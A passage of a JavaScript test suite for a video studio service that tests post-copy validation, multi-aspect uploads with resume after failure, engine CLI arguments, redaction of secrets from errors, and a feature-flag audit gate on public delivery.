    [{ hashtags: ["#two words"] }, "video_invalid_arguments", /hashtag/],
    [{ hashtags: Array.from({ length: 9 }, (_, i) => `tag${i}`) }, "video_invalid_arguments", /at most 8/],
  ]) {
    const error = structured(await svc.call("video_post_copy", { ...COPY, ...patch }));
    assert.equal(error.code, code, JSON.stringify(patch));
    assert.match(error.message, pattern);
  }
  // Inflections read as hype too; plain copy passes.
  assert.equal(structured(await svc.call("video_post_copy", { ...COPY, short: "Unleashed from spreadsheets." })).code, "video_post_copy_style");
  assert.equal(structured(await svc.call("video_post_copy", { ...COPY, short: "Bills go out on time." })).title, COPY.title);
});

test("video_deliver uploads the cut, narrow cuts, thumbnails and post copy into one folder", async (t) => {
  const requests = [];
  const fetchImpl = async (_url, init) => {
    const body = JSON.parse(init.body);
    requests.push(body);
    return { ok: true, status: 201, json: async () => ({ id: `art-${requests.length}` }) };
  };
  const engine = fakeEngine();
  const { svc } = await service(t, { fetchImpl, engine });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  seedCut(svc);
  structured(await svc.call("video_post_copy", COPY));
  const bad = structured(await svc.call("video_deliver", { slug: "launch", title: "Launch", aspects: ["4:5"] }));
  assert.equal(bad.code, "video_invalid_arguments");
  assert.equal(
    structured(await svc.call("video_deliver", { slug: "launch", title: "Launch", aspects: ["9:16", "9:16"] })).code,
    "video_invalid_arguments",
  );
  assert.equal(
    structured(await svc.call("video_deliver", { slug: "launch", title: "Launch", thumbnailAt: -1 })).code,
    "video_invalid_arguments",
  );

  const started = structured(
    await svc.call("video_deliver", { slug: "launch", title: "Launch", aspects: ["9:16", "1:1"], thumbnailAt: 12.5 }),
  );
  const done = await jobOutcome(svc, started);
  assert.deepEqual(
    requests.map((r) => [r.path, r.contentType ?? "markdown"]),
    [
      ["videos/launch/launch.mp4", "video/mp4"],
      ["videos/launch/launch.srt", "application/x-subrip"],
      ["videos/launch/launch-9x16.mp4", "video/mp4"],
      ["videos/launch/launch-9x16.srt", "application/x-subrip"],
      ["videos/launch/launch-1x1.mp4", "video/mp4"],
      ["videos/launch/launch-1x1.srt", "application/x-subrip"],
      ["videos/launch/launch-thumb.jpg", "image/jpeg"],
      ["videos/launch/launch-thumb-9x16.jpg", "image/jpeg"],
      ["videos/launch/post-copy.md", "markdown"],
    ],
  );
  assert.equal(Buffer.from(requests[2].contentBase64, "base64").toString(), "mp4-9x16");
  assert.equal(requests[2].metadata.aspect, "9:16");
  assert.match(requests[8].content, /^# Bulk invoicing in Ledgerly\n\n## Short\n\nSend every overdue/);
  assert.match(requests[8].content, /## Hashtags\n\n#invoicing #Ledgerly\n$/);
  assert.deepEqual(requests[8].metadata.postCopy.hashtags, ["#invoicing", "#Ledgerly"]);
  const { jobId: _jobId, state, ...result } = done;
  assert.equal(state, "succeeded");
  assert.deepEqual(result, {
    folder: "videos/launch/",
    mp4ArtifactId: "art-1",
    srtArtifactId: "art-2",
    cuts: [
      { aspect: "9:16", mp4ArtifactId: "art-3", srtArtifactId: "art-4", warnings: [] },
      { aspect: "1:1", mp4ArtifactId: "art-5", srtArtifactId: "art-6", warnings: [] },
    ],
    thumbnails: { landscape: "art-7", portrait: "art-8" },
    postCopyArtifactId: "art-9",
    visibility: "private",
    flagAudit: { pass: false, ran: false, declared: null, registry: null, flags: [], issues: ["qa reported no flag audit"] },
  });
  // Every artifact of the delivery, narrow cuts, thumbnails and post copy
  // included, carries the visibility and the flag audit.
  for (const r of requests) {
    assert.equal(r.metadata.visibility, "private", r.path);
    assert.deepEqual(r.metadata.flagAudit, result.flagAudit, r.path);
  }
  const ops = engine.calls.map((c) => [c.op, c.options.aspect ?? c.options.at]);
  assert.deepEqual(ops, [
    ["qa", undefined],
    ["reframe", "9:16"],
    ["reframe", "1:1"],
    ["thumbnail", 12.5],
  ]);
});

test("a failed delivery resumes: uploaded files and finished reframes are not redone", async (t) => {
  let failSquare = true;
  const uploads = [];
  const fetchImpl = async (_url, init) => {
    const body = JSON.parse(init.body);
    if (body.path.endsWith("-1x1.mp4") && failSquare) return { ok: false, status: 503, json: async () => ({}) };
    uploads.push(body.path);
    return { ok: true, status: 201, json: async () => ({ id: `art-${body.path}` }) };
  };
  const engine = fakeEngine();
  const { svc } = await service(t, { fetchImpl, engine });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  seedCut(svc);
  const args = { slug: "launch", title: "Launch", aspects: ["9:16", "1:1"] };
  const failed = await jobOutcome(svc, structured(await svc.call("video_deliver", args)));
  assert.equal(failed.state, "failed");
  failSquare = false;
  const done = await jobOutcome(svc, structured(await svc.call("video_deliver", args)));
  assert.equal(done.cuts[1].mp4ArtifactId, "art-videos/launch/launch-1x1.mp4");
  assert.deepEqual(uploads, [
    "videos/launch/launch.mp4",
    "videos/launch/launch.srt",
    "videos/launch/launch-9x16.mp4",
    "videos/launch/launch-9x16.srt",
    "videos/launch/launch-1x1.mp4",
    "videos/launch/launch-1x1.srt",
    "videos/launch/launch-thumb.jpg",
    "videos/launch/launch-thumb-9x16.jpg",
  ]);
  // 9:16 was done the first time; only 1:1 is reframed again.
  assert.deepEqual(
    engine.calls.filter((c) => c.op === "reframe").map((c) => c.options.aspect),
    ["9:16", "1:1", "1:1"],
  );
});

test("a stored post copy that no longer validates stops the delivery before any upload", async (t) => {
  const requests = [];
  const fetchImpl = async (_url, init) => {
    requests.push(JSON.parse(init.body).path);
    return { ok: true, status: 201, json: async () => ({ id: "x" }) };
  };
  const { svc } = await service(t, { fetchImpl });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  const out = seedCut(svc);
  fs.writeFileSync(path.join(out, "post-copy.json"), JSON.stringify({ title: "Revolutionary", short: "x" }));
  const error = structured(await svc.call("video_deliver", { slug: "launch", title: "Launch" }));
  assert.equal(error.code, "video_input_invalid");
  assert.deepEqual(requests, []);
});

// ---- the real engine CLI ----------------------------------------------------

// A child that prints `stdout` (the engine's --json line) and exits.
function engineChild({ stdout = "", stderr = "", code = 0 } = {}) {
  const child = fakeChild();
  child.stdout = new EventEmitter();
  child.stderr = new EventEmitter();
  setImmediate(() => {
    if (stderr) child.stderr.emit("data", stderr);
    if (stdout) child.stdout.emit("data", stdout);
    child.emit("close", code);
  });
  return child;
}

function realEngine(respond, extra = {}) {
  const spawned = [];
  const engine = createVideoEngine({
    whichImpl: (bin) => (bin === "video-engine" ? null : `/usr/local/bin/${bin}`),
    devBinImpl: () => "/checkout/packages/video-engine/bin/video-engine",
    chromiumCheck: () => true,
    env: { PATH: "/usr/bin", HOME: "/home/someone" },
    home: "/home/someone",
    spawnImpl: (bin, args, options) => {
      spawned.push({ bin, args, env: options.env });
      return engineChild(respond(args));
    },
    ...extra,
  });
  return { engine, spawned };
}

const ok = (command, result) => ({
  stdout: `${JSON.stringify({ ok: true, command, engineVersion: "0.1.0", result })}\n`,
});
const err = (command, code, message, exitCode = 1) => ({
  stdout: `${JSON.stringify({ ok: false, command, engineVersion: "0.1.0", error: { code, message, exitCode } })}\n`,
  code: exitCode,
});

test("engine argv matches the video-engine CLI: positional project, --sim-url, new subcommands", () => {
  assert.deepEqual(ENGINE_ARGS.sceneCompile({ project: "/p", scene: "s1", stepsFile: "/t/s.json" }), [
    "scene-compile",
    "/p",
    "--scene",
    "s1",
    "--steps",
    "/t/s.json",
  ]);
  assert.deepEqual(ENGINE_ARGS.manifestPatch({ project: "/p", patchFile: "/t/p.json" }), [
    "manifest-patch",
    "/p",
    "--patch",
    "/t/p.json",
  ]);
  assert.deepEqual(
    ENGINE_ARGS.simSnapshot({ url: "http://127.0.0.1:3011", route: "/a", out: "/o.jpg", maxBytes: 1048576, journal: "/j" }),
    ["sim-snapshot", "--sim-url", "http://127.0.0.1:3011", "--route", "/a", "--out", "/o.jpg", "--max-bytes", "1048576", "--journal", "/j"],
  );
  assert.deepEqual(ENGINE_ARGS.simControl({ url: "http://127.0.0.1:1", op: "scenario", argsFile: "/a.json", journal: "/j" }), [
    "sim-control",
    "--sim-url",
    "http://127.0.0.1:1",
    "--op",
    "scenario",
    "--args",
    "/a.json",
    "--journal",
    "/j",
  ]);
  assert.deepEqual(ENGINE_ARGS.record({ project: "/p", work: "/w", url: "http://127.0.0.1:1", scenes: ["a", "b"], journal: "/j" }), [
    "record",
    "/p",
    "--work",
    "/w",
    "--sim-url",
    "http://127.0.0.1:1",
    "--scenes",
    "a,b",
    "--sim-journal",
    "/j",
  ]);
  assert.deepEqual(ENGINE_ARGS.voice({ project: "/p", work: "/w" }), ["tts", "/p", "--work", "/w"]);
  assert.deepEqual(ENGINE_ARGS.build({ project: "/p", work: "/w", audioOnly: true }), ["build", "/p", "--work", "/w", "--audio-only"]);
  assert.deepEqual(ENGINE_ARGS.inspect({ project: "/p", work: "/w", at: [1.5, 3], out: "/o.jpg", maxBytes: 9 }), [
    "inspect",
    "/p",
    "--work",
    "/w",
    "--at",
    "1.5,3",
    "--out",
    "/o.jpg",
    "--max-bytes",
    "9",
  ]);
  assert.deepEqual(ENGINE_ARGS.qa({ project: "/p", work: "/w" }), ["qa", "/p", "--work", "/w"]);
  assert.deepEqual(ENGINE_ARGS.qa({ project: "/p", work: "/w", manifest: "/p/.snap.json" }), [
    "qa",
    "/p",
    "--work",
    "/w",
    "--manifest",
    "/p/.snap.json",
  ]);
});

test("the engine envelope: result on ok, mapped and scrubbed error codes otherwise", async () => {
  const { engine, spawned } = realEngine((args) => {
    if (args[0] === "qa") return ok("qa", { lufs: -16, pass: true });
    if (args[0] === "build")
      return err("build", "video_dependency_missing", "ffmpeg is not installed; install it with: brew install ffmpeg", 127);
    if (args[0] === "tts")
      return err("tts", "step_failed", `tts failed for ${TOKEN} in /home/someone/.ditto/studio/x`, 2);
    return { stdout: "not json", code: 0 };
  });
  assert.deepEqual(await engine.engine("qa", { project: "/p", work: "/w" }), { lufs: -16, pass: true });
  assert.equal(spawned[0].bin, "/checkout/packages/video-engine/bin/video-engine");
  assert.deepEqual(spawned[0].args, ["qa", "/p", "--work", "/w", "--json"]);

  await assert.rejects(engine.engine("build", { project: "/p", work: "/w" }), (e) => {
    assert.equal(e.code, "video_dependency_missing");
    assert.equal(e.install, "brew install ffmpeg");
    return true;
  });
  await assert.rejects(
    engine.engine("voice", { project: "/p", work: "/w" }, { secrets: [TOKEN], extraEnv: voiceEnv({ token: TOKEN, apiBase: "b" }) }),
    (e) => {
      assert.equal(e.code, "video_tool_failed");
      assert.equal(e.engineCode, "step_failed");
      assert.equal(e.message.includes(TOKEN), false);
      assert.equal(e.message.includes("/home/someone"), false);
      assert.match(e.message, /\[redacted\] in ~\/\.ditto/);
      return true;
    },
  );
  await assert.rejects(engine.engine("inspect", { project: "/p", work: "/w", at: "scenes", out: "/o", maxBytes: 1 }), (e) => {
    assert.equal(e.code, "video_tool_failed");
    return true;
  });
});

test("the engine is found on PATH first, then in a ditto-app checkout", () => {
  const onPath = createVideoEngine({ whichImpl: (bin) => `/opt/bin/${bin}`, devBinImpl: () => "/dev/engine" });
  assert.equal(onPath.missing(["video-engine"]), null);
  const devOnly = createVideoEngine({ whichImpl: () => null, devBinImpl: () => "/dev/engine" });
  assert.equal(devOnly.missing(["video-engine"]), null);
  // This test runs from a ditto-app checkout, so the dev lookup finds it.
  const found = devEngineBin(__dirname);
  if (fs.existsSync(path.resolve(__dirname, "../../../packages/video-engine/bin/video-engine")))
    assert.equal(found, path.resolve(__dirname, "../../../packages/video-engine/bin/video-engine"));
  assert.equal(devEngineBin(os.tmpdir()), null);
});

test("sim tools share one control journal per simulator, dropped when it stops", async (t) => {
  const engine = fakeEngine({
    simControl: async () => ({ ok: true, state: { scenario: "busy" } }),
    simSnapshot: async (options) => {
      fs.writeFileSync(options.out, Buffer.from([0xff, 0xd8, 0xff]));
      return { a11yTree: "- heading", screenshot: options.out, inflight: [] };
    },
    record: async () => ({ scenes: [{ name: "s1", durationSec: 2, events: 3 }], durationSec: 2, events: 3 }),
  });
  const spawnImpl = (_bin, args) => {
    const child = fakeChild();
    if (args[1] === "bun run build") setImmediate(() => child.emit("close", 0));
    return child;
  };
  const { svc } = await service(t, {
    engine,
    spawnImpl,
    fetchImpl: async () => ({ ok: true, status: 200 }),
    config: '[simulator]\nbuild = "bun run build"\nserve = "bun run serve"\nurl = "http://127.0.0.1:3999"\n',
  });
  const { simId } = structured(await svc.call("video_sim_start", { repo: "example-org/demo-app" }));
  const control = structured(await svc.call("video_sim_control", { simId, op: "scenario", args: { name: "busy" } }));
  assert.deepEqual(control, { ok: true, state: { scenario: "busy" } });
  await svc.call("video_sim_snapshot", { simId });
  const recorded = structured(await svc.call("video_scene_record", { slug: "launch", simId }));
  const finished = await jobOutcome(svc, recorded);
  assert.equal(finished.events, 3);
  assert.equal(finished.durationSec, 2);
  assert.deepEqual(finished.locatorFailures, []);

  const journals = engine.calls.map((c) => c.options.journal);
  assert.equal(journals.length, 3);
  assert.ok(journals[0].endsWith(`${simId}.journal.jsonl`));
  assert.ok(journals.every((j) => j === journals[0]));
  fs.writeFileSync(journals[0], '{"op":"scenario","args":{}}\n');
  await svc.call("video_sim_stop", { simId });
  assert.equal(fs.existsSync(journals[0]), false);
});

test("voice omits creditsUsed unless the engine reports it; deliver finds the cut via build/result.json", async (t) => {
  const engine = fakeEngine({
    voice: async () => ({ lines: [{ key: "s1", durSec: 1.5, aligned: true, source: "ditto" }] }),
  });
  const fetchImpl = async (_url, init) => {
    const body = JSON.parse(init.body);
    return { ok: true, status: 201, json: async () => ({ id: `id-${body.originalFilename || body.path}` }) };
  };
  const { svc } = await service(t, { engine, fetchImpl });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  dittoVoice(svc);
  const voiced = structured(await svc.call("video_voice_render", { slug: "launch" }));
  const done = await jobOutcome(svc, voiced);
  assert.deepEqual(done.lines, [{ key: "s1", durSec: 1.5, aligned: true }]);
  assert.equal("creditsUsed" in done, false);
  assert.deepEqual(engine.calls[0].ctx.extraEnv, { DITTO_TOKEN: TOKEN, DITTO_API_BASE: "https://api.heyditto.ai" });

  // The manifest's output name, not the slug, as the engine reports it.
  const work = path.join(svc.workRoot, "example-org", "demo-app", "launch");
  fs.mkdirSync(path.join(work, "out"), { recursive: true });
  fs.mkdirSync(path.join(work, "build"), { recursive: true });
  const mp4 = path.join(work, "out", "Launch-Demo.mp4");
  fs.writeFileSync(mp4, "mp4");
  fs.writeFileSync(mp4.replace(/\.mp4$/, ".srt"), "1\n");
  fs.writeFileSync(
    path.join(work, "build", "result.json"),
    JSON.stringify({ mp4, srt: mp4.replace(/\.mp4$/, ".srt"), durationSec: 1, audioOnly: false }),
  );
  const delivered = structured(await svc.call("video_deliver", { slug: "launch", title: "Launch" }));
  assert.equal(delivered.state, "succeeded");
});

test("scene names follow the engine: underscores pass, path segments do not", async (t) => {
  const engine = fakeEngine({
    sceneCompile: async (options) => {
      const file = path.join(options.project, "scenes", `${options.scene}.ts`);
      fs.mkdirSync(path.dirname(file), { recursive: true });
      fs.writeFileSync(file, "");
      return { file, record: "generated" };
    },
  });
  const { svc } = await service(t, { engine });
  const ok = await svc.call("video_scene_write", { slug: "launch", scene: "s1_list", steps: [{ hold: 100 }] });
  assert.equal(ok.isError, undefined, JSON.stringify(structured(ok)));
  assert.equal(structured(ok).file, path.join(".ditto", "videos", "launch", "scenes", "s1_list.ts"));
  for (const scene of ["../x", "a/b", "_lead", "x".repeat(65)]) {
    const refused = await svc.call("video_scene_write", { slug: "launch", scene, steps: [{ hold: 1 }] });
    assert.equal(structured(refused).code, "video_invalid_slug", scene);
  }
  const catalog = svc.tools.find((tool) => tool.name === "video_scene_write");
  assert.ok(new RegExp(catalog.inputSchema.properties.scene.pattern).test("s1_list"));
});

test("a Kokoro narration runs signed out and never sees the token", async (t) => {
  const engine = fakeEngine({ voice: async () => ({ lines: [{ key: "s1", durSec: 2, aligned: false }] }) });
  const { svc, repo } = await service(t, { engine });
  const project = path.join(repo, ".ditto", "videos", "launch");
  fs.mkdirSync(project, { recursive: true });
  for (const manifest of [{ tts: { provider: "kokoro" } }, { vo: { s1: "Hi." } }]) {
    fs.writeFileSync(path.join(project, "video.json"), JSON.stringify(manifest));
    const done = await jobOutcome(svc, structured(await svc.call("video_voice_render", { slug: "launch" })));
    assert.deepEqual(done.lines, [{ key: "s1", durSec: 2, aligned: false }], JSON.stringify(done));
  }
  // Signed in, a local provider still gets no token.
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  fs.writeFileSync(path.join(project, "video.json"), JSON.stringify({ tts: { provider: "kokoro" }, x: 1 }));
  await jobOutcome(svc, structured(await svc.call("video_voice_render", { slug: "launch" })));
  for (const call of engine.calls.filter((c) => c.op === "voice")) {
    assert.equal(call.ctx.extraEnv, undefined);
    assert.equal(call.ctx.secrets, undefined);
  }
  // The billed provider still needs a signed-in user.
  svc.setCredentials(null);
  fs.writeFileSync(path.join(project, "video.json"), JSON.stringify({ tts: { provider: "ditto" } }));
  assert.equal(structured(await svc.call("video_voice_render", { slug: "launch" })).code, "video_auth_required");
});

test("a full cut build renders the browser chrome first; audio-only does not", async (t) => {
  const engine = fakeEngine({
    build: async (options) => {
      fs.mkdirSync(path.join(options.work, "out"), { recursive: true });
      fs.writeFileSync(path.join(options.work, "out", "launch.mp4"), "x");
      fs.writeFileSync(path.join(options.work, "out", "launch.srt"), "x");
      return { mp4: "out/launch.mp4", srt: "out/launch.srt" };
    },
  });
  const { svc } = await service(t, { engine });
  await jobOutcome(svc, structured(await svc.call("video_cut_build", { slug: "launch" })));
  assert.deepEqual(
    engine.calls.map((c) => c.op),
    ["chrome", "build"],
  );
  assert.deepEqual(Object.keys(engine.calls[0].options).sort(), ["project", "work"]);
  assert.deepEqual(ENGINE_ARGS.chrome({ project: "/p", work: "/w" }), ["chrome", "/p", "--work", "/w"]);
  await jobOutcome(svc, structured(await svc.call("video_cut_build", { slug: "launch", audioOnly: true })));
  assert.deepEqual(
    engine.calls.map((c) => c.op),
    ["chrome", "build", "build"],
  );
  // Without Chromium a full build reports the missing dependency up front.
  engine.missing = (names) => (names.includes("chromium") ? { dependency: "chromium", install: "bunx playwright install chromium" } : null);
  const refused = structured(await svc.call("video_cut_build", { slug: "launch", audioOnly: false, computer: "x" }));
  assert.equal(refused.code, "video_dependency_missing");
});

test("a failed stage's last stderr lines reach the error, scrubbed", async () => {
  const { engine } = realEngine(() => ({
    ...err("build", "step_failed", "build exited with code 1"),
    stderr: [
      '{"progress":0.5}',
      "Traceback (most recent call last):",
      `  File "/home/someone/ditto/build.py", line 104, in <module> ${TOKEN}`,
      "FileNotFoundError: /home/someone/.ditto/studio/x/chrome/mask_full.png",
      "",
    ].join("\n"),
  }));
  await assert.rejects(engine.engine("build", { project: "/p", work: "/w" }, { secrets: [TOKEN] }), (e) => {
    assert.equal(e.code, "video_tool_failed");
    assert.match(e.message, /build exited with code 1 \(.*FileNotFoundError: ~\/\.ditto\/studio\/x\/chrome\/mask_full\.png\)/);
    assert.equal(e.message.includes(TOKEN), false);
    assert.equal(e.message.includes("/home/someone"), false);
    assert.equal(e.message.includes("progress"), false);
    return true;
  });
});

test("details report each checkout's [simulator] table and the missing tools", async (t) => {
  const engine = fakeEngine({
    missing: (names) => (names.includes("ffmpeg") ? { dependency: "ffmpeg", install: "brew install ffmpeg" } : null),
  });
  const withSim = await service(t, { engine, config: '[simulator]\nserve = "bun run sim"\n' });
  const details = await withSim.svc.details();
  assert.deepEqual(details.repos, [
    { key: "example-org/demo-app", path: withSim.repo, available: true, hasSimulator: true },
  ]);
  assert.deepEqual(
    details.dependencies.map((dep) => [dep.name, dep.installed]),
    [
      ["video-engine", true],
      ["uv", true],
      ["ffmpeg", false],
      ["chromium", true],
      ["omnisynth", true],
    ],
  );
  assert.equal(details.dependencies.find((dep) => dep.name === "ffmpeg").install, "brew install ffmpeg");
  assert.equal(details.dependencies.find((dep) => dep.name === "uv").install, "brew install uv");

  const bare = await service(t, { config: "[other]\nserve = 'x'\n" });
  assert.equal((await bare.svc.details()).repos[0].hasSimulator, false);
  fs.rmSync(bare.repo, { recursive: true, force: true });
  assert.deepEqual((await bare.svc.details()).repos[0], {
    key: "example-org/demo-app",
    path: bare.repo,
    available: false,
    hasSimulator: false,
  });
});

test("addRepo refusals carry a code Settings can explain", async (t) => {
  const root = tmp(t);
  const settings = new VideoStudioSettings({ userDataDir: path.join(root, "userData") });
  const plain = path.join(root, "plain");
  fs.mkdirSync(plain);
  await assert.rejects(settings.addRepo(plain), { code: "video-repo-not-checkout" });
  const noOrigin = path.join(root, "no-origin");
  fs.mkdirSync(noOrigin);
  git(noOrigin, "init", "-q");
  await assert.rejects(settings.addRepo(noOrigin), { code: "video-repo-no-origin" });
});

test("status lists recent jobs without paths or messages; projects and readCut serve the review player", async (t) => {
  const gate = deferred();
  const engine = fakeEngine({
    build: async (options, ctx) => {
      ctx.onProgress?.(0.4);
      await gate.promise;
      fs.mkdirSync(path.join(options.work, "out"), { recursive: true });
      fs.writeFileSync(path.join(options.work, "out", "launch.mp4"), "mp4-bytes");
      fs.writeFileSync(path.join(options.work, "out", "launch.srt"), "1\n00:00:00,000 --> 00:00:01,000\nHi\n");
      fs.mkdirSync(path.join(options.work, "build"), { recursive: true });
      fs.writeFileSync(
        path.join(options.work, "build", "result.json"),
        JSON.stringify({ mp4: "out/launch.mp4", srt: "out/launch.srt", durationSec: 61.5, lufs: -16.1 }),
      );
      return { mp4: "out/launch.mp4", srt: "out/launch.srt", durationSec: 61.5, lufs: -16.1 };
    },
  });
  const { svc } = await service(t, { engine });
  assert.deepEqual(await svc.projects(), []);
  const { jobId } = structured(await svc.call("video_cut_build", { slug: "launch" }));
  const running = svc.status().jobs.find((job) => job.jobId === jobId);
  assert.deepEqual(
    { ...running, startedAt: typeof running.startedAt },
    {
      jobId,
      tool: "video_cut_build",
      repo: "example-org/demo-app",
      slug: "launch",
      state: "running",
      progress: 0.4,
      startedAt: "number",
      finishedAt: null,
    },
  );
  gate.resolve();
  await svc.call("video_job_status", { jobId, waitSec: 5 });
  assert.equal(svc.status().jobs.find((job) => job.jobId === jobId).state, "succeeded");
  assert.equal(JSON.stringify(svc.status().jobs).includes("out/launch.mp4"), false);

  const projects = await svc.projects();
  assert.equal(projects.length, 1);
  assert.deepEqual(
    { ...projects[0], updatedAt: typeof projects[0].updatedAt },
    {
      repo: "example-org/demo-app",
      slug: "launch",
      sizeBytes: 9,
      updatedAt: "number",
      durationSec: 61.5,
      lufs: -16.1,
    },
  );
  const cut = await svc.readCut("example-org/demo-app", "launch");
  assert.equal(Buffer.from(cut.mp4).toString(), "mp4-bytes");
  assert.match(cut.captions, /Hi/);
  await assert.rejects(svc.readCut("example-org/demo-app", "../x"), { code: "video_invalid_slug" });
  await assert.rejects(svc.readCut("someone/else", "launch"), { code: "video_repo_not_registered" });
  svc.setEnabled(false);
  await assert.rejects(svc.readCut("example-org/demo-app", "launch"), { code: "video_studio_disabled" });
});

// A video project with the given video.json in the registered checkout.
function writeManifest(svc, manifest, slug = "launch") {
  const dir = path.join(svc.settings.resolveRepo("example-org/demo-app"), ".ditto", "videos", slug);
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, "video.json"), JSON.stringify(manifest));
}

function libraryFetch(requests) {
  return async (url, init) => {
    const body = JSON.parse(init.body);
    requests.push(body);
    return { ok: true, status: 201, json: async () => ({ id: body.path.endsWith(".mp4") ? "art-mp4" : "art-srt" }) };
  };
}

// A tool result, waiting for its job when it is still running and
// unwrapping a completed job's result as jobOutcome does.
async function settle(svc, result) {
  const s = structured(result);
  if (!(s.jobId && s.state === "running")) return s;
  const status = structured(await svc.call("video_job_status", { jobId: s.jobId, waitSec: 5 }));
  // A completed job nests its value under result; keep its state beside it,
  // as the inline result does.
  return status.result ? { state: status.state, ...status.result } : status;
}

const FAILING_AUDIT = {
  pass: false,
  declared: true,
  registry: { source: "ditto", fetchedAt: "2026-12-07T00:00:00Z" },
  flags: [{ key: "beta_flag", status: "uncovered", shownIn: ["s1"] }],
  issues: ["beta_flag is not GA and is shown in s1 without a beta lower-third or a recorded override"],
};
const PASSING_AUDIT = {
  pass: true,
  declared: true,
  registry: { source: "ditto" },
  flags: [{ key: "beta_flag", status: "override", override: { reason: "Launch day" } }],
  issues: [],
};

test("video_deliver refuses a public cut while its flag audit fails", async (t) => {
  const requests = [];
  let audit = FAILING_AUDIT;
  const engine = fakeEngine({ qa: async () => ({ pass: true, flagAudit: audit }) });
  const { svc } = await service(t, { engine, fetchImpl: libraryFetch(requests) });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  writeManifest(svc, { output: "launch.mp4", visibility: "public", flags: ["beta_flag"], scenes: [] });
  seedCut(svc);

  const refused = await settle(svc, await svc.call("video_deliver", { slug: "launch", title: "Launch" }));
  assert.equal(refused.code ?? refused.error?.code, "video_flag_audit_failed");
  assert.match(JSON.stringify(refused), /beta_flag is not GA/);
  assert.equal(requests.length, 0, "nothing uploads");
  // The audit reads the Ditto registry, so qa got the token by env only.
  const qaCall = engine.calls.find((c) => c.op === "qa");
  assert.equal(qaCall.ctx.extraEnv.DITTO_TOKEN, TOKEN);
  assert.deepEqual(qaCall.ctx.secrets, [TOKEN]);

  // With an override recorded the same cut delivers, audit attached.
  audit = PASSING_AUDIT;
  writeManifest(svc, {
    output: "launch.mp4",
    visibility: "public",
    flags: { used: ["beta_flag"], overrides: [{ key: "beta_flag", reason: "Launch day" }] },
    scenes: [],
  });
  const done = await settle(svc, await svc.call("video_deliver", { slug: "launch", title: "Launch" }));
  assert.equal(done.state, "succeeded");
  assert.equal(done.visibility, "public");
  assert.equal(done.flagAudit.pass, true);
  assert.deepEqual(requests[0].metadata.flagAudit.flags, [{ key: "beta_flag", status: "override", override: { reason: "Launch day" } }]);
  assert.equal(requests[0].metadata.visibility, "public");
});

test("a public delivery with aspects is refused before any reframe or upload when the audit fails", async (t) => {
  const requests = [];
  const engine = fakeEngine({ qa: async () => ({ flagAudit: FAILING_AUDIT }) });
  const { svc } = await service(t, { engine, fetchImpl: libraryFetch(requests) });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  writeManifest(svc, { output: "launch.mp4", visibility: "public", flags: ["beta_flag"], scenes: [] });
  seedCut(svc);
  structured(await svc.call("video_post_copy", COPY));
  const refused = await settle(
    svc,
    await svc.call("video_deliver", { slug: "launch", title: "Launch", aspects: ["9:16", "1:1"], thumbnail: true }),
  );
  assert.equal(refused.code ?? refused.error?.code, "video_flag_audit_failed");
  assert.deepEqual(requests, [], "nothing uploads");
  assert.deepEqual(
    engine.calls.map((c) => c.op),
    ["qa"],
    "no reframe or thumbnail runs",
  );
});

test("a public cut must declare its flags; private and Library delivery attach a failing audit", async (t) => {
  const requests = [];
  const engine = fakeEngine({ qa: async () => ({ flagAudit: { ...PASSING_AUDIT, declared: false, flags: [] } }) });
  const { svc } = await service(t, { engine, fetchImpl: libraryFetch(requests) });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  writeManifest(svc, { output: "launch.mp4", visibility: "public", scenes: [] });
  seedCut(svc);
  const undeclared = await settle(svc, await svc.call("video_deliver", { slug: "launch", title: "Launch" }));
  assert.equal(undeclared.code ?? undeclared.error?.code, "video_flag_audit_failed");
  assert.match(JSON.stringify(undeclared), /declare the flags/);
  // No flags block: the audit reads no registry, so qa never sees the token.
  assert.equal(engine.calls.find((c) => c.op === "qa").ctx.extraEnv, undefined);

  for (const visibility of ["library", undefined]) {
    const failing = fakeEngine({ qa: async () => ({ flagAudit: FAILING_AUDIT }) });
    const run = await service(t, { engine: failing, fetchImpl: libraryFetch(requests) });
    run.svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
    writeManifest(run.svc, { output: "launch.mp4", ...(visibility ? { visibility } : {}), flags: ["beta_flag"], scenes: [] });
    seedCut(run.svc);
    const done = await settle(run.svc, await run.svc.call("video_deliver", { slug: "launch", title: "Launch" }));
    assert.equal(done.state, "succeeded", JSON.stringify(done));
    assert.equal(done.visibility, visibility ?? "private");
    assert.equal(done.flagAudit.pass, false);
    assert.equal(requests.at(-1).metadata.flagAudit.issues.length, 1);
  }

  // A private cut whose audit cannot run still delivers, saying why.
  const broken = fakeEngine({ qa: async () => Promise.reject(new Error("uv is not installed")) });
  const run = await service(t, { engine: broken, fetchImpl: libraryFetch(requests) });
  run.svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  seedCut(run.svc);
  const done = await settle(run.svc, await run.svc.call("video_deliver", { slug: "launch", title: "Launch" }));
  assert.equal(done.state, "succeeded");
  assert.deepEqual(done.flagAudit.issues, ["uv is not installed"]);
  // It did not run, so it does not claim the manifest declares no flags.
  assert.equal(done.flagAudit.ran, false);
  assert.equal(done.flagAudit.declared, null);
});

test("video_cut_qa reports visibility and the flag audit", async (t) => {
  const engine = fakeEngine({ qa: async () => ({ lufs: -16, flagAudit: FAILING_AUDIT, pass: true }) });
  const { svc } = await service(t, { engine });
  writeManifest(svc, { output: "launch.mp4", visibility: "public", flags: { used: ["x"], registry: { source: "growthbook", file: "f.json" } }, scenes: [] });
  svc.setCredentials({ token: TOKEN, apiBase: "https://api.heyditto.ai" });
  const r = structured(await svc.call("video_cut_qa", { slug: "launch" }));
  assert.equal(r.visibility, "public");
  assert.equal(r.flagAudit.pass, false);
  // GrowthBook reads a committed file: no token.
  assert.equal(engine.calls.find((c) => c.op === "qa").ctx.extraEnv, undefined);
});

// ---- the publish gate under concurrency and failure ---------------------------

const projectDirOf = (svc, slug = "launch") =>
